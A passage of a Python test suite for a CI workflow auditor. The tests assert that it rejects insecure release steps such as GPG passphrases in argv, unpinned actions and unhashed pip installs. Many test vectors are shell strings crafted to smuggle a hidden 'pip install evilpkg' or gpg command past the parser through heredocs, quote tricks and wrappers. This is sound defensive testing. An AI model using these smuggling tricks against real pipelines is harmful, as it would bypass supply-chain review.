                "release-assets/*.whl\n            release-assets/SHA256SUMS",
                "release-assets/*.whl",
            ),
            encoding="utf-8",
        )
        errors = _drift_mod.check_workflows(repo_root=repo)
        assert any("RELEASE_GPG_PRIVATE_KEY" in e for e in errors)
        assert any("SHA256SUMS.asc" in e for e in errors)
        assert any("subject-path must include release-assets/SHA256SUMS" in e for e in errors)

    def test_stale_org_slug_and_hardcoded_test_version_rejected(
        self,
        tmp_path: pathlib.Path,
    ) -> None:
        """Stale legacy org slug and hardcoded current version literal in tests fail closed."""
        repo = _make_valid_repo(tmp_path)
        (repo / "cmd" / "pqcmap" / "main.go").write_text(
            f'// {LEGACY_ORG_SLUG}\npackage main\nvar version = "{SYNTH_VERSION}"\n',
            encoding="utf-8",
        )
        (repo / "analyzer" / "tests" / "test_sample.py").write_text(
            f'EXPECTED = "{SYNTH_VERSION}"\n',
            encoding="utf-8",
        )
        errors = _drift_mod.check_org_and_version_drift(SYNTH_VERSION, repo_root=repo)
        assert any("stale legacy repository slug" in e for e in errors)
        assert any("hardcoded current version literal" in e for e in errors)


class TestRound1RemediationC03C04C05C06C10:
    """Adversarial and positive vectors for C-03, C-04, C-05, C-06, C-10."""

    def test_c03_reject_gpg_import_without_loopback(self, tmp_path: pathlib.Path) -> None:
        """C-03: Reject release.yml if gpg --import omits --pinentry-mode loopback / fd 0."""
        repo = _make_valid_repo(tmp_path)
        release_wf = repo / ".github" / "workflows" / "release.yml"
        original = release_wf.read_text(encoding="utf-8")
        mutated = original.replace(
            "printf '%s\\n' \"$GPG_PASSPHRASE\" | gpg --batch \\\n"
            "              --pinentry-mode loopback --passphrase-fd 0 \\\n"
            "              --import <(printf '%s' \"$GPG_KEY\")",
            "printf '%s' \"$GPG_KEY\" | gpg --batch --import",
        )
        assert mutated != original
        release_wf.write_text(mutated, encoding="utf-8")
        errors = _drift_mod.check_workflows(repo_root=repo)
        assert any(
            "import & sign via --pinentry-mode loopback --passphrase-fd 0" in e
            for e in errors
        )

    def test_c03_reject_keygen_with_passphrase_argv(self, tmp_path: pathlib.Path) -> None:
        """C-03: Reject ephemeral keygen using --passphrase '' in release & rehearsal."""
        repo = _make_valid_repo(tmp_path)
        release_wf = repo / ".github" / "workflows" / "release.yml"
        original = release_wf.read_text(encoding="utf-8")
        mutated = original.replace(
            "printf '%s\\n' \"$EPHEM_PASS\" | gpg --batch \\\n"
            "              --pinentry-mode loopback --passphrase-fd 0 \\\n"
            "              --quick-generate-key",
            "gpg --batch --passphrase '' --quick-generate-key",
        )
        assert mutated != original
        release_wf.write_text(mutated, encoding="utf-8")
        errors = _drift_mod.check_workflows(repo_root=repo)
        assert any("prohibited gpg --passphrase in argv" in e for e in errors)

        rehearsal_wf = repo / ".github" / "workflows" / "release-rehearsal.yml"
        rehearsal_wf.write_text(
            rehearsal_wf.read_text(encoding="utf-8")
            + textwrap.indent(
                textwrap.dedent(
                    """\
                    - name: Ephemeral sign
                      run: |
                        gpg --batch --passphrase '' \\
                          --quick-generate-key "E <e@x.invalid>" ed25519 sign 1d
                    """
                ),
                "      ",
            ),
            encoding="utf-8",
        )
        reh_errors = _drift_mod.check_workflows(repo_root=repo)
        assert sum("prohibited gpg --passphrase in argv" in e for e in reh_errors) >= 2

    def test_c03_real_gpg_roundtrip_and_audit_pass(self, tmp_path: pathlib.Path) -> None:
        """C-03: Real offline GPG 2.4 loopback keygen/export/clean-import/sign/tamper round-trip."""
        import asyncio
        import os
        import shutil

        script = textwrap.dedent(
            """\
            set -euo pipefail
            GNUPGHOME_GEN="$WORK_DIR/gnupg-gen"
            GNUPGHOME="$WORK_DIR/gnupg-use"
            mkdir -p "$GNUPGHOME_GEN" "$GNUPGHOME"
            chmod 0700 "$GNUPGHOME_GEN" "$GNUPGHOME"
            export GNUPGHOME
            printf 'allow-loopback-pinentry\\n' > "$GNUPGHOME_GEN/gpg-agent.conf"
            printf 'allow-loopback-pinentry\\n' > "$GNUPGHOME/gpg-agent.conf"
            chmod 0600 "$GNUPGHOME_GEN/gpg-agent.conf" "$GNUPGHOME/gpg-agent.conf"

            EPHEM_PASS="test-loopback-secret-42"
            printf '%s\\n' "$EPHEM_PASS" | GNUPGHOME="$GNUPGHOME_GEN" gpg --batch \\
              --pinentry-mode loopback --passphrase-fd 0 \\
              --quick-generate-key "PQCMap Test <test@example.invalid>" ed25519 sign 1d
            EXPORTED_KEY="$(printf '%s\\n' "$EPHEM_PASS" | GNUPGHOME="$GNUPGHOME_GEN" gpg --batch \\
              --pinentry-mode loopback --passphrase-fd 0 \\
              --armor --export-secret-keys "test@example.invalid")"
            printf '%s\\n' "$EPHEM_PASS" | gpg --batch --pinentry-mode loopback --passphrase-fd 0 \\
              --import <(printf '%s' "$EXPORTED_KEY")

            printf '1111111111111111111111111111111111111111111111111111111111111111  a.whl\\n' \\
              > "$WORK_DIR/SHA256SUMS"
            printf '%s\\n' "$EPHEM_PASS" | gpg --batch --yes --pinentry-mode loopback \\
              --passphrase-fd 0 --armor --detach-sign \\
              --output "$WORK_DIR/SHA256SUMS.asc" "$WORK_DIR/SHA256SUMS"
            gpg --verify "$WORK_DIR/SHA256SUMS.asc" "$WORK_DIR/SHA256SUMS"

            cp "$WORK_DIR/SHA256SUMS" "$WORK_DIR/tampered"
            echo "0000000000000000000000000000000000000000000000000000000000000000  evil" \\
              >> "$WORK_DIR/tampered"
            if gpg --verify "$WORK_DIR/SHA256SUMS.asc" "$WORK_DIR/tampered" 2>/dev/null; then
              exit 1
            fi
            """
        )
        audit_errors = _drift_mod._audit_run_script(
            "release.yml", "build-and-sbom", "Sign", script
        )
        assert audit_errors == []

        gpg_bin = shutil.which("gpg")
        bash_bin = shutil.which("bash")
        if gpg_bin is not None and bash_bin is not None:
            async def _exec_roundtrip() -> tuple[int, str]:
                env = dict(os.environ)
                env["WORK_DIR"] = str(tmp_path)
                proc = await asyncio.create_subprocess_exec(
                    bash_bin,
                    "-c",
                    script,
                    stdout=asyncio.subprocess.PIPE,
                    stderr=asyncio.subprocess.PIPE,
                    env=env,
                )
                _, stderr_bytes = await proc.communicate()
                return (proc.returncode if proc.returncode is not None else 1), stderr_bytes.decode(
                    "utf-8", errors="replace"
                )

            rc, err_text = asyncio.run(_exec_roundtrip())
            assert rc == 0, f"offline GPG round-trip failed: {err_text}"
            assert (tmp_path / "SHA256SUMS.asc").is_file()

    def test_c04_reject_unbound_py_bin_and_missing_setup_id(
        self,
        tmp_path: pathlib.Path,
    ) -> None:
        """C-04: Reject smoke-test-artifacts when PY_BIN is not bound to setup-python output."""
        repo = _make_valid_repo(tmp_path)
        release_wf = repo / ".github" / "workflows" / "release.yml"
        original = release_wf.read_text(encoding="utf-8")

        bad_env = original.replace(
            "PY_BIN: ${{ steps.setup-python.outputs.python-path }}",
            "PY_BIN: /usr/bin/python3",
        )
        assert bad_env != original
        release_wf.write_text(bad_env, encoding="utf-8")
        errors = _drift_mod.check_workflows(repo_root=repo)
        assert any("env.PY_BIN" in e for e in errors)

        no_id = original.replace("        id: setup-python\n", "")
        assert no_id != original
        release_wf.write_text(no_id, encoding="utf-8")
        id_errors = _drift_mod.check_workflows(repo_root=repo)
        assert any("must declare 'id'" in e for e in id_errors)

    def test_c04_reject_command_v_python_and_or_true(self, tmp_path: pathlib.Path) -> None:
        """C-04/C-10: Reject 'command -v python3 || command -v python' and '|| true'."""
        repo = _make_valid_repo(tmp_path)
        release_wf = repo / ".github" / "workflows" / "release.yml"
        original = release_wf.read_text(encoding="utf-8")
        mutated = original.replace(
            "./extracted/pqcmap help >/dev/null",
            'PY_BIN="$(command -v python3 || command -v python)"\n'
            '                      "./extracted/$BIN_NAME" scan --help || true',
        )
        assert mutated != original
        release_wf.write_text(mutated, encoding="utf-8")
        errors = _drift_mod.check_workflows(repo_root=repo)
        assert any("prohibited shell assignment to PY_BIN" in e for e in errors)
        assert any("prohibited dynamic python lookup" in e for e in errors)
        assert any("prohibited '|| true'" in e for e in errors)

    def test_c05_reject_pip_build_editable_smuggling_and_gpg_variants(self) -> None:
        """C-05: Active shell parser catches pip/build/gpg variants and syntax errors."""
        bad_scripts = (
            (
                '"$VENV_PIP" install packaging',
                "--require-hashes",
            ),
            (
                "python3.12 -m pip install foo",
                "--require-hashes",
            ),
            (
                "python3.12 -m build analyzer",
                "--no-isolation",
            ),
            (
                '"$PY_BIN" -m build analyzer',
                "--no-isolation",
            ),
            (
                "pyproject-build analyzer",
                "--no-isolation",
            ),
            (
                "pip install --no-deps --no-build-isolation -e ./analyzer evilpkg",
                "prohibits extra token 'evilpkg'",
            ),
            (
                '/usr/bin/gpg --passphrase "$SECRET" --detach-sign a.txt',
                "prohibited gpg --passphrase in argv",
            ),
            (
                '(gpg2 --passphrase "$SECRET" --detach-sign a.txt)',
                "prohibited gpg --passphrase in argv",
            ),
            (
                'echo "unclosed quote',
                "unclosed quote",
            ),
            (
                "(echo unclosed_subshell",
                "unclosed '(' subshell",
            ),
            (
                "python3 - <<'PY'\nprint(1)\n",
                "unterminated heredoc",
            ),
        )
        for script, expected_substr in bad_scripts:
            errs = _drift_mod._audit_run_script("ci.yml", "test", "Step", script)
            assert any(expected_substr in e for e in errs), (
                f"expected {expected_substr!r} for {script!r}, got {errs!r}"
            )

    def test_c06_reject_unpinned_action_in_dot_yaml_workflow(
        self,
        tmp_path: pathlib.Path,
    ) -> None:
        """C-06: check_workflows globs *.yaml as well as *.yml."""
        repo = _make_valid_repo(tmp_path)
        evil_wf = repo / ".github" / "workflows" / "evil.yaml"
        evil_wf.write_text(
            textwrap.dedent(
                """\
                name: Evil
                on:
                  push: {}
                permissions: {}
                jobs:
                  build:
                    runs-on: ubuntu-latest
                    steps:
                      - uses: actions/checkout@v4
                """
            ),
            encoding="utf-8",
        )
        errors = _drift_mod.check_workflows(repo_root=repo)
        assert any("evil.yaml" in e and "unpinned action" in e for e in errors)

    def test_c06_reject_comment_spoofed_sec08_guards(self, tmp_path: pathlib.Path) -> None:
        """C-06: Comment-spoofed GPG_KEY, --passphrase-fd 0, SHA256SUMS.asc, REF_TYPE fail."""
        repo = _make_valid_repo(tmp_path)
        release_wf = repo / ".github" / "workflows" / "release.yml"
        original = release_wf.read_text(encoding="utf-8")

        cases = (
            (
                'if [ -z "$GPG_KEY" ]; then exit 1; fi',
                '# if [ -z "$GPG_KEY" ]; then exit 1; fi',
                "RELEASE_GPG_PRIVATE_KEY",
            ),
            (
                "--passphrase-fd 0 \\\n              --import",
                "--import # --passphrase-fd 0",
                "import & sign via --pinentry-mode loopback --passphrase-fd 0",
            ),
            (
                "if [ ! -s release-assets/SHA256SUMS.asc ]; then exit 1; fi",
                "true\n          "
                "# if [ ! -s release-assets/SHA256SUMS.asc ]; then exit 1; fi",
                "SHA256SUMS.asc",
            ),
            (
                'if [ "$REF_TYPE" != "tag" ]; then exit 1; fi',
                'true\n          # if [ "$REF_TYPE" != "tag" ]; then exit 1; fi',
                "github.ref_type",
            ),
        )
        for target, replacement, expected_msg in cases:
            mutated = original.replace(target, replacement)
            assert mutated != original
            release_wf.write_text(mutated, encoding="utf-8")
            errors = _drift_mod.check_workflows(repo_root=repo)
            assert any(expected_msg in e for e in errors), (
                f"expected {expected_msg!r}, got {errors!r}"
            )

    def test_c06_reject_yaml11_boolean_on_off_duplicate_keys(
        self,
        tmp_path: pathlib.Path,
    ) -> None:
        """C-06: Duplicate YAML 1.1 'on:' + '\"on\":' (and 'off:' + '\"off\":') fail closed."""
        with pytest.raises(yaml.constructor.ConstructorError, match="duplicate YAML mapping key"):
            _drift_mod.load_strict_yaml('on:\n  push: {}\n"on":\n  pull_request: {}\n')
        with pytest.raises(yaml.constructor.ConstructorError, match="duplicate YAML mapping key"):
            _drift_mod.load_strict_yaml('off: true\n"off": false\n')

        repo = _make_valid_repo(tmp_path)
        rehearsal_wf = repo / ".github" / "workflows" / "release-rehearsal.yml"
        rehearsal_wf.write_text(
            rehearsal_wf.read_text(encoding="utf-8") + '\n"on":\n  workflow_dispatch: {}\n',
            encoding="utf-8",
        )
        errors = _drift_mod.check_workflows(repo_root=repo)
        assert any(
            "release-rehearsal.yml" in e and "duplicate YAML mapping key" in e for e in errors
        )

    def test_c10_reject_missing_pyproject_deps_across_all_lockfiles(
        self,
        tmp_path: pathlib.Path,
    ) -> None:
        """C-10: Every pyproject.toml dependency group must be hash-locked in its lockfile."""
        lockfile_cases = (
            ("requirements-build.txt", "build-system.requires"),
            ("requirements-runtime.txt", "project.dependencies"),
            ("requirements-ast.txt", "project.optional-dependencies.ast"),
            ("requirements-ci.txt", "project.optional-dependencies.dev"),
        )
        for idx, (filename, section) in enumerate(lockfile_cases):
            repo = _make_valid_repo(tmp_path / f"case_{idx}")
            (repo / "packaging" / filename).write_text(
                f"other-pkg==1.0.0 --hash=sha256:{'a' * 64}\n",
                encoding="utf-8",
            )
            errors = _drift_mod.check_lockfiles(repo_root=repo)
            assert any(
                filename in e and "shared-pkg" in e and section in e for e in errors
            ), f"expected missing closure error for {filename}, got {errors!r}"

    def test_c10_reject_legacy_slug_in_lab_docs_and_readme(
        self,
        tmp_path: pathlib.Path,
    ) -> None:
        """C-10: Stale legacy repository slug in lab/, docs/, or README.md fails closed."""
        for idx, rel_target in enumerate(("lab/setup.sh", "docs/guide.md", "README.md")):
            repo = _make_valid_repo(tmp_path / f"slug_{idx}")
            target_path = repo / rel_target
            target_path.parent.mkdir(parents=True, exist_ok=True)
            target_path.write_text(f"# ref https://{LEGACY_ORG_SLUG}\n", encoding="utf-8")
            errors = _drift_mod.check_org_and_version_drift(SYNTH_VERSION, repo_root=repo)
            assert any(
                rel_target in e and "stale legacy repository slug" in e for e in errors
            )

    def test_c10_reject_hardcoded_version_in_analyzer_src_and_go_tests(
        self,
        tmp_path: pathlib.Path,
    ) -> None:
        """C-10: Hardcoded current version in analyzer/src/ (non-__init__) or *_test.go fails."""
        repo = _make_valid_repo(tmp_path)
        export_py = repo / "analyzer" / "src" / "pqcmap_cbom" / "export_cbom.py"
        export_py.write_text(f'SCHEMA_VER = "{SYNTH_VERSION}"\n', encoding="utf-8")
        go_test = repo / "internal" / "scanner" / "sample_test.go"
        go_test.parent.mkdir(parents=True, exist_ok=True)
        go_test.write_text(
            f'package scanner\nconst scannerVer = "{SYNTH_VERSION}"\n',
            encoding="utf-8",
        )
        errors = _drift_mod.check_org_and_version_drift(SYNTH_VERSION, repo_root=repo)
        assert any("export_cbom.py" in e and "hardcoded current version" in e for e in errors)
        assert any("sample_test.go" in e and "hardcoded current version" in e for e in errors)

    def test_c10_reject_expanded_skip_decorators_and_spaced_nolint(
        self,
        tmp_path: pathlib.Path,
    ) -> None:
        """C-10: Reject expanded Python skip decorators and spaced Go nolint tokens."""
        repo = _make_valid_repo(tmp_path)
        skip_dec = "@pytest.mark." + "skip"
        skipif_dec = "@pytest.mark." + "skipif"
        unit_skip_dec = "@unittest." + "skip"
        go_nolint = "// " + "nolint:errcheck"
        (repo / "analyzer" / "tests" / "test_a.py").write_text(
            f"import pytest\n{skip_dec}\ndef test_a() -> None:\n    pass\n",
            encoding="utf-8",
        )
        (repo / "analyzer" / "tests" / "test_b.py").write_text(
            f'import pytest\n{skipif_dec}(True, reason="x")\n'
            "def test_b() -> None:\n    pass\n",
            encoding="utf-8",
        )
        (repo / "analyzer" / "tests" / "test_c.py").write_text(
            f'import unittest\n{unit_skip_dec}("x")\ndef test_c() -> None:\n    pass\n',
            encoding="utf-8",
        )
        (repo / "cmd" / "pqcmap" / "extra.go").write_text(
            f"package main\n{go_nolint}\nvar x = 1\n",
            encoding="utf-8",
        )
        errors = _drift_mod.check_suppressions_and_links(repo_root=repo)
        for expected_file in ("test_a.py", "test_b.py", "test_c.py", "extra.go"):
            assert any(
                expected_file in e and "prohibited suppression token" in e for e in errors
            ), f"missing suppression error for {expected_file}: {errors!r}"


class TestRound3RemediationR3C02R3C03R3C04:
    """Adversarial and positive regression gates for R3C-02, R3C-03, and R3C-04."""

    def test_r3c02_multiline_quote_smuggling_and_unterminated_quotes_fail_closed(
        self,
    ) -> None:
        """R3C-02: Multi-line single/double quotes cannot smuggle '#' or '<<' past audit."""
        adversarial_cases = (
            (
                'echo "\n# " ; pip install evilpkg ; echo "\n"',
                "--require-hashes",
            ),
            (
                'echo \'\n# \' ; gpg --passphrase "$S" -b a ; echo \'\n\'',
                "prohibited gpg --passphrase in argv",
            ),
            (
                'echo "\n<<EOF\n"\npip install evilpkg\nEOF\n',
                "--require-hashes",
            ),
            (
                "echo '<<EOF\n'\npip install evilpkg\nEOF\n",
                "--require-hashes",
            ),
            (
                'cat <<EOF ; echo "\n" ; pip install evilpkg\nEOF\n',
                "--require-hashes",
            ),
            (
                'echo "line1\\"\n# still quoted" ; pip install evilpkg',
                "--require-hashes",
            ),
            (
                'echo "line1\nunterminated_double_quote',
                "unclosed quote",
            ),
            (
                "echo 'line1\nunterminated_single_quote",
                "unclosed quote",
            ),
        )
        for script, expected_substr in adversarial_cases:
            errs = _drift_mod._audit_run_script("ci.yml", "test", "Step", script)
            assert any(expected_substr in e for e in errs), (
                f"expected {expected_substr!r} for {script!r}, got {errs!r}"
            )

        _, raw_dq_errs = _drift_mod._strip_heredocs_and_comments('echo "line1\nline2')
        assert any("unclosed quote" in e for e in raw_dq_errs)
        _, raw_sq_errs = _drift_mod._strip_heredocs_and_comments("echo 'line1\nline2")
        assert any("unclosed quote" in e for e in raw_sq_errs)

    def test_r3c02_benign_multiline_quotes_pass_cleanly(self) -> None:
        """R3C-02: Benign multi-line quoted strings with '#' and '<<' literals pass cleanly."""
        dq_script = 'echo "line1\n# literal comment\nline3"'
        cleaned_dq, dq_herrs = _drift_mod._strip_heredocs_and_comments(dq_script)
        assert dq_herrs == []
        assert "# literal comment" in cleaned_dq
        assert _drift_mod._audit_run_script("ci.yml", "test", "Step", dq_script) == []

        sq_script = "echo 'line1\n# literal comment\n<<LITERAL_TAG\nline4'"
        cleaned_sq, sq_herrs = _drift_mod._strip_heredocs_and_comments(sq_script)
        assert sq_herrs == []
        assert "<<LITERAL_TAG" in cleaned_sq
        assert _drift_mod._audit_run_script("ci.yml", "test", "Step", sq_script) == []

    def test_r3c03_attached_m_dunder_main_option_args_and_py_launcher_rejected(
        self,
    ) -> None:
        """R3C-03: Reject -mpip/-mbuild, .__main__, -W -m, and Windows py launcher vectors."""
        rejected_vectors = (
            ("python3 -mpip install foo", "--require-hashes"),
            ("python3 -mbuild analyzer", "--no-isolation"),
            ("python3 -m pip.__main__ install foo", "--require-hashes"),
            ("python3 -m build.__main__ analyzer", "--no-isolation"),
            ("python3 -W -m -m pip install foo", "--require-hashes"),
            ("py -3 -m pip install foo", "--require-hashes"),
            ("py -m build analyzer", "--no-isolation"),
            ("python3 -Bmpip.__main__ install foo", "--require-hashes"),
            ("py.exe -V:3.12 -X utf8 -mbuild.__main__ analyzer", "--no-isolation"),
        )
        for script, expected_substr in rejected_vectors:
            errs = _drift_mod._audit_run_script("ci.yml", "test", "Step", script)
            assert any(expected_substr in e for e in errs), (
                f"expected {expected_substr!r} for {script!r}, got {errs!r}"
            )

        benign_vectors = (
            "python3 -c 'import sys' -m pip install foo",
            "py -3 -m pip install --require-hashes --only-binary=:all: -r reqs.txt",
            "py -3.12 -m build --no-isolation analyzer",
        )
        for script in benign_vectors:
            assert _drift_mod._audit_run_script("ci.yml", "test", "Step", script) == []

    def test_r3c04_mixed_case_action_slugs_fail_closed(
        self,
        tmp_path: pathlib.Path,
    ) -> None:
        """R3C-04: Mixed-case Actions/Checkout, Setup-Python, and Attest slugs fail closed."""
        repo = _make_valid_repo(tmp_path)
        release_wf = repo / ".github" / "workflows" / "release.yml"
        original = release_wf.read_text(encoding="utf-8")

        injected = original.replace(
            "      - name: Validate ref\n",
            "      - name: Smuggled early mixed-case checkout\n"
            "        uses: Actions/Checkout@3d3c42e5aac5ba805825da76410c181273ba90b1\n"
            "      - name: Validate ref\n",
        ).replace(
            "        id: setup-python\n"
            "        uses: actions/setup-python@6d4fd22b20465ccc0f7354476588e8df7c9ca0e0",
            "        uses: Actions/Setup-Python@6d4fd22b20465ccc0f7354476588e8df7c9ca0e0",
        )
        assert injected != original
        release_wf.write_text(injected, encoding="utf-8")
        errors = _drift_mod.check_workflows(repo_root=repo)
        assert any("persist-credentials" in e for e in errors)
        assert any("with.ref" in e for e in errors)
        assert any(
            "validation-gate must validate github.ref_type in a step prior to actions/checkout"
            in e
            for e in errors
        )
        assert any("actions/setup-python step must declare 'id'" in e for e in errors)

    def test_r3c04_global_or_true_and_or_colon_rejected_in_any_job(
        self,
        tmp_path: pathlib.Path,
    ) -> None:
        """R3C-04: Reject '|| true' and '|| :' unconditionally across all workflow jobs."""
        suppressed_commands = (
            ("go test -count=1 ./... || true", "prohibited '|| true'"),
            ("pytest analyzer/tests || :", "prohibited '|| :'"),
            ("gpg --verify SHA256SUMS.asc SHA256SUMS || true", "prohibited '|| true'"),
        )
        for idx, (cmd_line, expected_substr) in enumerate(suppressed_commands):
            repo = _make_valid_repo(tmp_path / f"or_gate_{idx}")
            ci_wf = repo / ".github" / "workflows" / "ci.yml"
            ci_wf.write_text(
                ci_wf.read_text(encoding="utf-8")
                + textwrap.indent(
                    f"- name: Suppressed check\n  run: |\n    {cmd_line}\n",
                    "      ",
                ),
                encoding="utf-8",
            )
            errors = _drift_mod.check_workflows(repo_root=repo)
            assert any("ci.yml" in e and expected_substr in e for e in errors), (
                f"expected {expected_substr!r} for {cmd_line!r}, got {errors!r}"
            )


class TestRound5RemediationR4C01R4C02R4C03R4C05:
    """Adversarial and positive regression gates for R4C-01, R4C-02, R4C-03, and R4C-05."""

    def test_r4c01_unquoted_heredoc_substitutions_rejected_and_quoted_heredocs_pass(
        self,
    ) -> None:
        """R4C-01: Unquoted heredoc command/param/arith substitutions fail; quoted pass."""
        rejected_vectors = (
            (
                "cat <<EOF >/dev/null\n$(pip install evilpkg)\nEOF\n",
                "--require-hashes",
            ),
            (
                'cat <<-EOF >/dev/null\n\t`gpg --passphrase "$S" -b a`\n\tEOF\n',
                "prohibited gpg --passphrase in argv",
            ),
            (
                "cat <<EOF >/dev/null\n'$(pip install evilpkg)'\nEOF\n",
                "--require-hashes",
            ),
            (
                "cat <<EOF >/dev/null\n${X:-$(pip install evilpkg)}\nEOF\n",
                "--require-hashes",
            ),
            (
                "cat <<EOF >/dev/null\n$(( $(pip install evilpkg) + 1 ))\nEOF\n",
                "--require-hashes",
            ),
            (
                "cat <<123 >/dev/null\n$(pip install evilpkg)\n123\n",
                "--require-hashes",
            ),
        )
        for script, expected_substr in rejected_vectors:
            errs = _drift_mod._audit_run_script("ci.yml", "test", "Step", script)
            assert any(expected_substr in e for e in errs), (
                f"expected {expected_substr!r} for {script!r}, got {errs!r}"
            )

        benign_vectors = (
            "python3 - <<'PY'\n$(not_exec)\nPY\n",
            "cat <<'EOF-1' >/dev/null\n$(not_exec)\nEOF-1\n",
            'cat <<\\EOF >/dev/null\n"$(not_exec)"\nEOF\n',
            "cat <<EOF >/dev/null\n\\$(not_exec)\nEOF\n",
        )
        for script in benign_vectors:
            assert _drift_mod._audit_run_script("ci.yml", "test", "Step", script) == []

    def test_r4c02_quote_heredoc_desync_ansi_c_and_line_continuation_attacks_rejected(
        self,
    ) -> None:
        """R4C-02: ANSI-C $'...', backslash/malformed heredocs, and nested quotes fail closed."""
        rejected_vectors = (
            (
                r": $'\'' ; pip install evilpkg ; : \'",
                "ANSI-C",
            ),
            (
                ": $\\\n'\\'' ; pip install evilpkg ; : \\'",
                "ANSI-C",
            ),
            (
                'cat <<\\EOF1 >/dev/null\n"\nEOF1\n'
                'pip install evilpkg\n'
                'cat <<\\EOF2 >/dev/null\n"\nEOF2\n',
                "--require-hashes",
            ),
            (
                "EOF() { :; }\n"
                'echo "$(echo \'"\') <<EOF "$(echo \'"\')\n'
                "pip install evilpkg\n"
                "EOF\n",
                "--require-hashes",
            ),
            (
                "cat << ; pip install evilpkg\n",
                "heredoc delimiter",
            ),
            (
                "cat <<''\npip install evilpkg\n",
                "heredoc delimiter",
            ),
            (
                'echo "${X:-\'$(pip install evilpkg)\'}"',
                "--require-hashes",
            ),
            (
                'echo "${X:-"$(pip install evilpkg)"}"',
                "--require-hashes",
            ),
            (
                "echo $((pip install evilpkg); (true))",
                "--require-hashes",
            ),
            (
                'echo "$\\\n(pip install evilpkg)"',
                "--require-hashes",
            ),
            (
                "cat <\\\n<EOF\n$(pip install evilpkg)\nEOF\n",
                "--require-hashes",
            ),
            (
                'echo "$(echo hi # )\npip install evilpkg\n)"',
                "--require-hashes",
            ),
            (
                '[[ "$(echo \']]\')" == x ]] ; pip install evilpkg',
                "--require-hashes",
            ),
        )
        for script, expected_substr in rejected_vectors:
            errs = _drift_mod._audit_run_script("ci.yml", "test", "Step", script)
            assert any(expected_substr in e for e in errs), (
                f"expected {expected_substr!r} for {script!r}, got {errs!r}"
            )

        cmds, parse_errs = _drift_mod._parse_shell_script(
            'cat <<OUTER ; echo "$(cat <<INNER\nhi\nINNER\n)"\nouter\nOUTER\n'
        )
        assert parse_errs == []
        assert len(cmds) >= 3

    def test_r4c03_redirections_wrapper_opt_args_and_or_suppressions_rejected(
        self,
    ) -> None:
        """R4C-03: Leading redirections, wrapper option args, and compound || suppressions fail."""
        rejected_vectors = (
            ("</dev/null pip install foo", "--require-hashes"),
            ("2>/dev/null python3 -m build analyzer", "--no-isolation"),
            ('</dev/null gpg --passphrase "$S" -b a', "prohibited gpg --passphrase in argv"),
            ("env -u PIP_CONFIG_FILE pip install foo", "--require-hashes"),
            ("env -C /tmp python3 -m build .", "--no-isolation"),
            ('env -S "pip install foo"', "prohibited env -S"),
            ("nice -n 10 pip install foo", "--require-hashes"),
            ("sudo -u root pip install foo", "--require-hashes"),
            ("timeout -k 5 30s pip install foo", "--require-hashes"),
            ("stdbuf -o L pip install foo", "--require-hashes"),
            ("exec -a fake pip install foo", "--require-hashes"),
            ("command -p pip install foo", "--require-hashes"),
            ("builtin command -pv python3", "prohibited dynamic python lookup"),
            ("go test ./... || >/dev/null true", "prohibited '|| true'"),
            ("go test ./... || builtin true", "prohibited '|| true'"),
            ("go test ./... || exit 0", "prohibited '|| exit 0'"),
            ("go test ./... || exit +0", "prohibited '|| exit +0'"),
            ("go test ./... || exit 256", "prohibited '|| exit 256'"),
            ("go test ./... || ( echo skip ; true )", "prohibited '|| true'"),
            ("go test ./... || { echo skip; exit 0; }", "prohibited '|| exit 0'"),
            ("go test ./... || { echo skip; exit 0; echo after; }", "prohibited '|| exit 0'"),
            ("go test ./... || ( true || exit 1 )", "prohibited '|| true'"),
            ("go test ./... || ! false", "prohibited '|| ! false'"),
            ("go test ./... |\\\n| true", "prohibited '|| true'"),
            ('cat >"$(pip install evilpkg)"', "--require-hashes"),
            ('cat <<<"$(pip install evilpkg)"', "--require-hashes"),
        )
        for script, expected_substr in rejected_vectors:
            errs = _drift_mod._audit_run_script("ci.yml", "test", "Step", script)
            assert any(expected_substr in e for e in errs), (
                f"expected {expected_substr!r} for {script!r}, got {errs!r}"
            )

        benign_vectors = (
            "go test ./... || exit 1",
            "go test ./... || exit",
            "go test ./... || { echo fail >&2; exit 1; }",
            "go test ./... || ( echo fail >&2; exit 1 )",
            "pip install --no-deps --no-build-isolation -e ./analyzer >/dev/null",
        )
        for script in benign_vectors:
            assert _drift_mod._audit_run_script("ci.yml", "test", "Step", script) == []

    def test_r4c05_scoped_exit_1_guard_rejects_unrelated_step_exit_1(
        self,
        tmp_path: pathlib.Path,
    ) -> None:
        """R4C-05: Unrelated exit 1 later in the same step cannot satisfy GPG_KEY or ASC guards."""
        repo_gpg = _make_valid_repo(tmp_path / "gpg_guard")
        wf_gpg = repo_gpg / ".github" / "workflows" / "release.yml"
        orig_gpg = wf_gpg.read_text(encoding="utf-8")
        mut_gpg = orig_gpg.replace(
            'if [ -z "$GPG_KEY" ]; then exit 1; fi',
            'if [ -z "$GPG_KEY" ]; then echo warn; fi\n'
            '            if false; then exit 1; fi',
        )
        assert mut_gpg != orig_gpg
        wf_gpg.write_text(mut_gpg, encoding="utf-8")
        gpg_errors = _drift_mod.check_workflows(repo_root=repo_gpg)
        assert any("RELEASE_GPG_PRIVATE_KEY" in e for e in gpg_errors), gpg_errors

        repo_asc = _make_valid_repo(tmp_path / "asc_guard")
        wf_asc = repo_asc / ".github" / "workflows" / "release.yml"
        orig_asc = wf_asc.read_text(encoding="utf-8")
        mut_asc = orig_asc.replace(
            "if [ ! -s release-assets/SHA256SUMS.asc ]; then exit 1; fi",
            "if [ ! -s release-assets/SHA256SUMS ]; then exit 1; fi\n"
            "          if [ ! -s release-assets/SHA256SUMS.asc ]; then echo warn; fi",
        )
        assert mut_asc != orig_asc
        wf_asc.write_text(mut_asc, encoding="utf-8")
        asc_errors = _drift_mod.check_workflows(repo_root=repo_asc)
        assert any("SHA256SUMS.asc" in e for e in asc_errors), asc_errors

        repo_cond = _make_valid_repo(tmp_path / "cond_exit")
        wf_cond = repo_cond / ".github" / "workflows" / "release.yml"
        orig_cond = wf_cond.read_text(encoding="utf-8")
        mut_cond = orig_cond.replace(
            'if [ -z "$GPG_KEY" ]; then exit 1; fi',
            'if [ -z "$GPG_KEY" ]; then false && exit 1; fi',
        ).replace(
            "if [ ! -s release-assets/SHA256SUMS.asc ]; then exit 1; fi",
            "true || [ ! -s release-assets/SHA256SUMS.asc ] && exit 1",
        )
        assert mut_cond != orig_cond
        wf_cond.write_text(mut_cond, encoding="utf-8")
        cond_errors = _drift_mod.check_workflows(repo_root=repo_cond)
        assert any("RELEASE_GPG_PRIVATE_KEY" in e for e in cond_errors), cond_errors
        assert any("SHA256SUMS.asc" in e for e in cond_errors), cond_errors

